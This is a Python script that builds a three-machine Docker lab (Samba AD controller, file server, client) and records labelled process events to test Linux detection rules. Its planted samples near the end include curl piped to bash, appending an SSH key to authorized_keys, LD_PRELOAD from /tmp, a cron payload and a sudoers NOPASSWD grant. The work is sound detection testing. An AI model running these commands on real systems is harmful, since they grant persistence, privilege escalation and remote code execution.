"""Build the three-machine viveka.lab and record labelled process events.

Machines, all Ubuntu 24.04:

- viveka-dc, hostname VIVEKA-DC, Samba Active Directory domain VIVEKA / viveka.lab
- viveka-fts, hostname VIVEKA-FTS, HTTP file server
- viveka-cl1, hostname VIVEKA-CL1, client that runs the planted commands

The administrator password is a lab-only value for the containers this script
creates. Set LAB_PASSWORD to choose it. If that variable is unset, the script
generates a throwaway value and does not store it in the repository. It is
not a credential for any other system. Authorized use only: this script
builds containers you run on a machine you own.
"""

from __future__ import annotations

import json
import os
import secrets
import subprocess
import sys
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
OUT = ROOT / "lab"
IMAGE = "ubuntu@sha256:168a88cc61bdd95c8f871e3903d4e0a525e340c2b28a70dadd6d1503ecc7c391"
NETWORK = "viveka"


def _lab_password() -> str:
    """Return LAB_PASSWORD, or a throwaway value when the variable is unset."""
    chosen = os.environ.get("LAB_PASSWORD", "").strip()
    if not chosen:
        chosen = secrets.token_urlsafe(18)
        if not any(character.isdigit() for character in chosen):
            chosen += "7"
        if not any(character.islower() for character in chosen):
            chosen += "a"
        if not any(character.isupper() for character in chosen):
            chosen += "A"
    if "'" in chosen or "\n" in chosen or "\x00" in chosen:
        raise SystemExit("LAB_PASSWORD cannot contain a single quote or a newline")
    return chosen


LAB_PASSWORD = _lab_password()


def _docker() -> list[str]:
    probe = subprocess.run(["docker", "info"], capture_output=True, text=True)
    if probe.returncode == 0:
        return ["docker"]
    return ["sudo", "docker"]


DOCKER = _docker()


def run(
    args: list[str], *, check: bool = True, input_text: str | None = None
) -> subprocess.CompletedProcess[str]:
    print("+", " ".join(args[:8]), flush=True)
    return subprocess.run(args, check=check, text=True, input=input_text, capture_output=True)


def docker(args: list[str], *, check: bool = True) -> subprocess.CompletedProcess[str]:
    return run([*DOCKER, *args], check=check)


def exec_in(name: str, script: str, *, user: str | None = None) -> subprocess.CompletedProcess[str]:
    cmd = [*DOCKER, "exec"]
    if user:
        cmd.extend(["-u", user])
    cmd.extend([name, "bash", "-lc", script])
    print(f"+ exec {name}", flush=True)
    return subprocess.run(cmd, text=True, capture_output=True)


def reset() -> None:
    for name in ("viveka-cl1", "viveka-fts", "viveka-dc"):
        docker(["rm", "-f", name], check=False)
    existing = docker(["network", "ls", "--format", "{{.Name}}"], check=False)
    if NETWORK in existing.stdout.split():
        docker(["network", "rm", NETWORK], check=False)
    docker(["network", "create", NETWORK])
    open_lab_bridge()


def start(name: str, hostname: str, *, privileged: bool = False) -> None:
    command = ["run", "-d", "--name", name, "--hostname", hostname, "--network", NETWORK]
    if privileged:
        command.append("--privileged")
    command.extend([IMAGE, "sleep", "infinity"])
    docker(command)


def open_lab_bridge() -> None:
    """This VM enforces iptables-legacy, and Docker writes the other backend.

    Without a legacy masquerade and forward rule, containers cannot reach the
    package mirror. The commands are a no-op when that split is absent.
    """
    probe = subprocess.run(["sudo", "iptables-legacy", "-S"], capture_output=True, text=True)
    if probe.returncode != 0:
        return
    inspected = docker(["network", "inspect", NETWORK])
    data = json.loads(inspected.stdout)[0]
    bridge = "br-" + data["Id"][:12]
    subnet = data["IPAM"]["Config"][0]["Subnet"]
    legacy = ["sudo", "iptables-legacy"]
    forward = [
        [*legacy, "-C", "FORWARD", "-i", bridge, "-j", "ACCEPT"],
        [*legacy, "-C", "FORWARD", "-o", bridge, "-j", "ACCEPT"],
    ]
    inserts = [
        [*legacy, "-I", "FORWARD", "1", "-i", bridge, "-j", "ACCEPT"],
        [*legacy, "-I", "FORWARD", "1", "-o", bridge, "-j", "ACCEPT"],
    ]
    for check, insert in zip(forward, inserts, strict=True):
        if subprocess.run(check, capture_output=True).returncode != 0:
            subprocess.run(insert, check=True)
    nat = [
        *legacy,
        "-t",
        "nat",
        "-C",
        "POSTROUTING",
        "-s",
        subnet,
        "!",
        "-o",
        bridge,
        "-j",
        "MASQUERADE",
    ]
    if subprocess.run(nat, capture_output=True).returncode != 0:
        subprocess.run(
            [
                *legacy,
                "-t",
                "nat",
                "-A",
                "POSTROUTING",
                "-s",
                subnet,
                "!",
                "-o",
                bridge,
                "-j",
                "MASQUERADE",
            ],
            check=True,
        )


def main() -> int:
    reset()
    start("viveka-dc", "VIVEKA-DC", privileged=True)
    start("viveka-fts", "VIVEKA-FTS")
    start("viveka-cl1", "VIVEKA-CL1")
    inventory: dict[str, object] = {"image": IMAGE, "machines": []}
    inventory["machines"] = [
        _provision_dc(),
        _provision_fts(),
        _provision_cl1(),
    ]
    OUT.mkdir(exist_ok=True)
    rendered = json.dumps(inventory, indent=2).replace(LAB_PASSWORD, "[lab-password]") + "\n"
    (OUT / "inventory.json").write_text(rendered, encoding="utf-8")
    print(rendered, end="")
    return 0


def _os_brief(name: str) -> dict[str, str]:
    values = _os_release(name)
    return {
        "pretty_name": values.get("PRETTY_NAME", ""),
        "version_id": values.get("VERSION_ID", ""),
        "version": values.get("VERSION", ""),
    }


def _os_release(name: str) -> dict[str, str]:
    result = exec_in(name, "cat /etc/os-release")
    values: dict[str, str] = {}
    for line in result.stdout.splitlines():
        if "=" not in line:
            continue
        key, value = line.split("=", 1)
        values[key] = value.strip().strip('"')
    return values


def _provision_dc() -> dict[str, object]:
    install = exec_in(
        "viveka-dc",
        "export DEBIAN_FRONTEND=noninteractive; "
        "apt-get update -qq && apt-get install -y -qq samba-ad-dc samba-ad-provision "
        "samba-common-bin krb5-user winbind dnsutils >/tmp/apt.log && "
        "samba -V && command -v samba-tool",
    )
    record: dict[str, object] = {
        "name": "viveka-dc",
        "hostname": "VIVEKA-DC",
        "role": "Active Directory domain controller",
        "os": _os_brief("viveka-dc"),
        "install_rc": install.returncode,
        "samba_version": "",
        "domain": {},
    }
    version = exec_in("viveka-dc", "samba -V || true")
    record["samba_version"] = version.stdout.strip()
    if install.returncode != 0:
        record["provision_rc"] = install.returncode
        record["provision_error"] = (install.stderr or install.stdout)[-800:]
        return record
    provision = exec_in(
        "viveka-dc",
        "set -e; mkdir -p /run/samba /var/run/samba /var/log/samba; "
        "ip=$(hostname -I | awk '{print $1}'); "
        "cp /etc/hosts /tmp/hosts.viveka; "
        "grep -v -E 'VIVEKA-DC|viveka.lab' /tmp/hosts.viveka > /tmp/hosts.new || true; "
        "printf '%s VIVEKA-DC.viveka.lab VIVEKA-DC\\n' \"$ip\" "
        "| cat - /tmp/hosts.new > /tmp/hosts.final; "
        "mount --bind /tmp/hosts.final /etc/hosts; "
        "rm -f /etc/samba/smb.conf; "
        "samba-tool domain provision --use-rfc2307 "
        "--realm=VIVEKA.LAB --domain=VIVEKA --server-role=dc "
        "--dns-backend=SAMBA_INTERNAL "
        f"--adminpass='{LAB_PASSWORD}'; "
        "samba -D; sleep 3; samba-tool domain info 127.0.0.1",
    )
    record["provision_rc"] = provision.returncode
    kept = [
        line
        for line in provision.stdout.splitlines()
        if line.startswith(("Forest", "Domain", "Netbios", "DC ", "Server site", "Client site"))
    ]
    record["domain_info"] = "\n".join(kept)
    packages = exec_in(
        "viveka-dc",
        "dpkg-query -W -f='${Package} ${Version}\\n' samba samba-common-bin",
    )
    record["packages"] = packages.stdout.strip()
    if provision.returncode != 0:
        record["provision_error"] = provision.stderr[-800:]
    ip = docker(
        ["inspect", "-f", "{{range.NetworkSettings.Networks}}{{.IPAddress}}{{end}}", "viveka-dc"]
    )
    record["ip"] = ip.stdout.strip()
    return record


def _provision_fts() -> dict[str, object]:
    script = r"""
export DEBIAN_FRONTEND=noninteractive
apt-get update -qq && apt-get install -y -qq python3 >/tmp/apt.log
mkdir -p /srv
printf '%s\n' '#!/bin/sh' 'echo viveka-lab-ok' > /srv/payload.sh
chmod 644 /srv/payload.sh
hostname
python3 --version
"""
    result = exec_in("viveka-fts", script)
    docker(
        ["exec", "-d", "viveka-fts", "python3", "-m", "http.server", "--directory", "/srv", "8080"]
    )
    check = exec_in(
        "viveka-fts",
        "sleep 0.5; python3 - << 'PY'\n"
        "import urllib.request\n"
        "print(urllib.request.urlopen("
        "'http://127.0.0.1:8080/payload.sh', timeout=5).read().decode())\n"
        "PY",
    )
    result_rc = (
        0
        if result.returncode == 0 and check.returncode == 0
        else check.returncode or result.returncode
    )
    result.returncode = result_rc
    result.stdout = result.stdout + check.stdout
    ip = docker(
        ["inspect", "-f", "{{range.NetworkSettings.Networks}}{{.IPAddress}}{{end}}", "viveka-fts"]
    )
    return {
        "name": "viveka-fts",
        "hostname": "VIVEKA-FTS",
        "role": "HTTP file transfer server",
        "os": _os_brief("viveka-fts"),
        "ip": ip.stdout.strip(),
        "http_rc": result.returncode,
        "http_body": result.stdout[-500:],
        "error": "" if result.returncode == 0 else result.stderr[-500:],
    }


def _provision_cl1() -> dict[str, object]:
    fts_ip = docker(
        ["inspect", "-f", "{{range.NetworkSettings.Networks}}{{.IPAddress}}{{end}}", "viveka-fts"]
    ).stdout.strip()
    dc_ip = docker(
        ["inspect", "-f", "{{range.NetworkSettings.Networks}}{{.IPAddress}}{{end}}", "viveka-dc"]
    ).stdout.strip()
    setup = f"""
export DEBIAN_FRONTEND=noninteractive
apt-get update -qq && apt-get install -y -qq python3 curl dnsutils >/tmp/apt.log
useradd -m -s /bin/bash viveka.admin || true
mkdir -p /home/viveka.admin/.ssh /tmp
chown -R viveka.admin:viveka.admin /home/viveka.admin
printf '%s viveka-fts.viveka.lab viveka-fts\\n' '{fts_ip}' >> /etc/hosts
printf '%s VIVEKA-DC.viveka.lab viveka-dc\\n' '{dc_ip}' >> /etc/hosts
hostname
id viveka.admin
python3 --version
curl --version | head -1
"""
    setup_result = exec_in("viveka-cl1", setup)
    planted_user = exec_in("viveka-cl1", _USER_PLANTED, user="viveka.admin")
    planted_root = exec_in("viveka-cl1", _ROOT_PLANTED)
    planted_rc = planted_user.returncode or planted_root.returncode
    planted_out = planted_user.stdout + planted_root.stdout
    planted_err = planted_user.stderr + planted_root.stderr
    events = []
    for line in planted_out.splitlines():
        if line.startswith("EVENT "):
            events.append(json.loads(line[len("EVENT ") :]))
    _write_events(events)
    dns = exec_in(
        "viveka-cl1",
        f"command -v host >/dev/null && host -t SRV _ldap._tcp.viveka.lab {dc_ip} || true",
    )
    join = exec_in(
        "viveka-cl1",
        "set +e; export DEBIAN_FRONTEND=noninteractive; "
        "apt-get install -y -qq samba-common-bin krb5-user >/tmp/apt-join.log; "
        f"cat > /etc/krb5.conf << EOF\n"
        "[libdefaults]\n"
        "    default_realm = VIVEKA.LAB\n"
        "    dns_lookup_kdc = false\n"
        "[realms]\n"
        "    VIVEKA.LAB = {\n"
        f"        kdc = {dc_ip}\n"
        f"        admin_server = {dc_ip}\n"
        "    }\n"
        "EOF\n"
        "printf '%s\\n' '[global]' '   workgroup = VIVEKA' "
        "'   security = ADS' '   realm = VIVEKA.LAB' > /etc/samba/smb.conf; "
        f"printf '%s\\n' '{LAB_PASSWORD}' | kinit Administrator@VIVEKA.LAB; echo kinit:$?; "
        f"net ads join -k -S {dc_ip}; echo join:$?; net ads testjoin; echo testjoin:$?",
    )
    return {
        "name": "viveka-cl1",
        "hostname": "VIVEKA-CL1",
        "role": "Client that runs planted and benign commands",
        "os": _os_brief("viveka-cl1"),
        "setup_rc": setup_result.returncode,
        "plant_rc": planted_rc,
        "events": len(events),
        "ldap_srv": dns.stdout.strip(),
        "join_output": (join.stdout + join.stderr)[-800:],
        "error": "" if planted_rc == 0 else (planted_err or setup_result.stderr)[-800:],
    }


def _capture_script(calls: str) -> str:
    return f"""python3 - << 'PY'
import json, os, shutil, subprocess
from pathlib import Path

def capture(name, label, rule, argv):
    proc = subprocess.Popen(argv, stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True)
    try:
        exe = os.readlink(f"/proc/{{proc.pid}}/exe")
        raw = Path(f"/proc/{{proc.pid}}/cmdline").read_bytes().replace(b"\\x00", b" ").decode()
        uid = Path(f"/proc/{{proc.pid}}/status").read_text().split("Uid:")[1].split()[0]
        if not raw.strip():
            raw = " ".join(argv)
    except (FileNotFoundError, PermissionError):
        exe = os.path.realpath(shutil.which(argv[0]) or argv[0])
        raw = " ".join(argv)
        uid = str(os.getuid())
    proc.wait(timeout=20)
    login = subprocess.check_output(["id", "-nu", uid], text=True).strip()
    host = Path("/etc/hostname").read_text().strip()
    event = {{
        "name": name,
        "label": label,
        "rule": rule,
        "timestamp": "2026-12-15T12:00:00Z",
        "logsource": {{"category": "process_creation", "product": "linux"}},
        "event": {{
            "Hostname": host + ".viveka.lab",
            "User": login,
            "Image": exe,
            "CommandLine": raw.strip(),
        }},
    }}
    print("EVENT " + json.dumps(event))

{calls}
PY
"""


_USER_PLANTED = _capture_script(
    """
capture("curl-pipe-bash", "positive", "linux_download_piped_to_shell",
        ["bash", "-c", "curl -fsSL http://viveka-fts.viveka.lab:8080/payload.sh | bash"])
capture("curl-to-file", "negative", "linux_download_piped_to_shell",
        ["bash", "-c",
         "curl -fsSL http://viveka-fts.viveka.lab:8080/payload.sh -o /tmp/payload.sh"])
capture("append-redirect", "positive", "linux_authorized_keys_append",
        ["bash", "-c",
         "echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAILabKeyOnlyForFixtures "
         "viveka.admin@viveka-cl1.viveka.lab' >> "
         "/home/viveka.admin/.ssh/authorized_keys"])
capture("read-only-cat", "negative", "linux_authorized_keys_append",
        ["cat", "/home/viveka.admin/.ssh/authorized_keys"])
capture("crontab-list", "negative", "linux_cron_tmp_payload",
        ["bash", "-c", "crontab -l || true"])
capture("preload-tmp", "positive", "linux_ld_preload_tmp",
        ["bash", "-c", "LD_PRELOAD=/tmp/labpreload.so /usr/bin/id"])
capture("preload-usr-lib", "negative", "linux_ld_preload_tmp",
        ["bash", "-c", "LD_PRELOAD=/usr/lib/libfaketime.so.1 /usr/bin/id"])
capture("socket-subprocess-connect", "positive", "linux_python_socket_subprocess",
        ["python3", "-c",
         "import socket,subprocess; socket.socket(); subprocess.run(['true']); print('connect')"])
capture("socket-only", "negative", "linux_python_socket_subprocess",
        ["python3", "-c", "import socket; print(socket.gethostname())"])
"""
)

_ROOT_PLANTED = _capture_script(
    """
capture("cron-d-tmp-payload", "positive", "linux_cron_tmp_payload",
        ["bash", "-c", "echo '* * * * * viveka.admin /tmp/lab-payload' >> /etc/cron.d/labjob"])
capture("redirect-nopasswd", "positive", "linux_sudoers_nopasswd",
        ["bash", "-c", "echo 'viveka.admin ALL=(ALL) NOPASSWD: ALL' > /etc/sudoers.d/viveka"])
capture("sudoers-without-nopasswd", "negative", "linux_sudoers_nopasswd",
        ["bash", "-c", "echo 'viveka.admin ALL=(ALL) /usr/bin/id' > /etc/sudoers.d/viveka-limited"])
"""
)


def _write_events(events: list[dict[str, object]]) -> None:
    grouped: dict[str, list[dict[str, object]]] = {}
    for event in events:
        rule = str(event.pop("rule"))
        grouped.setdefault(rule, []).append(event)
    for rule, rows in grouped.items():
        path = OUT / "samples" / "linux" / f"{rule}.jsonl"
        path.parent.mkdir(parents=True, exist_ok=True)
        lines = [json.dumps(row, ensure_ascii=False) for row in rows]
        path.write_text("\n".join(lines) + "\n", encoding="utf-8")


if __name__ == "__main__":
    try:
        raise SystemExit(main())
    except subprocess.CalledProcessError as exc:
        sys.stderr.write(exc.stderr or exc.stdout or str(exc))
        raise SystemExit(exc.returncode) from exc
